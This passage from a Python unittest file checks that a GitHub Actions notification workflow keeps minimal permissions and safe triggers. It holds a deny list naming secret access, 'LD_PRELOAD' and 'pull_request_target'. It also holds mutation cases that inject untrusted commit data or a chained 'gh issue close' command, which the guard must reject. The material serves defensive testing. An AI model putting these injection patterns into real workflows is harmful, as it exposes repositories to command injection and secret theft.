        self.assertNotRegex(workflow, r"\bif\s*:")
        remainder = re.sub(r"\$\{\{.*?\}\}", "", workflow, flags=re.S)
        self.assertNotRegex(remainder, r"\b(?:github|secrets|inputs|vars|needs|steps|matrix|env)\s*[.\[]")
        for word in ("secrets.", "pull_request", "workflow_run", "issue_comment", "GITHUB_EVENT_PATH", "continue-on-error",
                     "pull-requests:", "actions:", "id-token", "write-all", "read-all", "contents: write",
                     "anthropic", "openai", "claude", "codex", "shell:", "defaults:", "container:", "services:",
                     "BASH_ENV", "PATH:", "LD_PRELOAD", "PYTHONPATH", "github.event.head_commit", "github.event.commits"):
            self.assertNotIn(word, workflow.lower() if word.islower() else workflow, word)

    def test_it_may_write_to_issues_and_read_contents_and_nothing_else(self):
        self.check(self.workflow)

    def test_the_guard_refuses_more(self):
        workflow = self.workflow
        mutations = (
            workflow.replace("      issues: write\n", "      issues: write\n      pull-requests: write\n"),
            workflow.replace("      contents: read\n", "      contents: write\n"),
            workflow.replace("permissions: {}\n", "permissions: write-all\n"),
            workflow.replace("      - name: Read main without a credential\n",
                             "      - uses: actions/checkout@v4\n      - name: Read main without a credential\n"),
            workflow.replace("  workflow_dispatch:\n", "  workflow_dispatch:\n  issue_comment:\n    types: [created]\n"),
            workflow.replace("  workflow_dispatch:\n", "  workflow_dispatch:\n  pull_request_target:\n"),
            workflow.replace("branches: [main]", "branches: ['**']"),
            workflow.replace("          RUN_ID: ${{ github.run_id }}\n",
                             "          RUN_ID: ${{ github.run_id }}\n          MESSAGE: ${{ github.event.head_commit.message }}\n"),
            workflow.replace("run: python3 tooling/decide/notify.py", 'run: python3 tooling/decide/notify.py "${{ github.event.after }}"'),
            workflow.replace("run: python3 tooling/decide/notify.py", "run: python3 tooling/decide/notify.py && gh issue close 1"),
            workflow.replace("--branch main", "--branch \"$GITHUB_REF_NAME\""),
            workflow + "      - run: echo unexpected\n",
            workflow.replace("    runs-on: ubuntu-latest\n", "    runs-on: self-hosted\n"),
            workflow.replace("        working-directory: main\n", "        working-directory: main\n        shell: python {0}\n"),
            workflow.replace("    steps:\n", "    if: github.actor == 'x'\n    steps:\n"),
            workflow.replace("  cancel-in-progress: false\n", "  cancel-in-progress: true\n"),
        )
        for number, mutation in enumerate(mutations):
            self.assertNotEqual(mutation, workflow, number)
            with self.subTest(mutation=number), self.assertRaises(AssertionError):
                self.check(mutation)

    def test_it_adds_no_job_to_the_required_gate(self):
        gate = (ROOT / ".github/workflows/ci-gate.yml").read_text(encoding="utf-8")
        self.assertNotIn("decision-notify", gate)
        self.assertNotIn("notify.py", gate)

    def test_the_script_reads_from_the_event_only_what_the_workflow_gives_it(self):
        script = (ROOT / "tooling/decide/notify.py").read_text(encoding="utf-8")
        self.assertEqual(sorted(set(re.findall(r"os\.environ\.get\(\"([A-Z_]+)\"", script))),
                         ["AFTER", "BEFORE", "EVENT_NAME", "RUN_ID"])
        self.assertNotIn("GITHUB_EVENT_PATH", script)


if __name__ == "__main__":
    unittest.main()
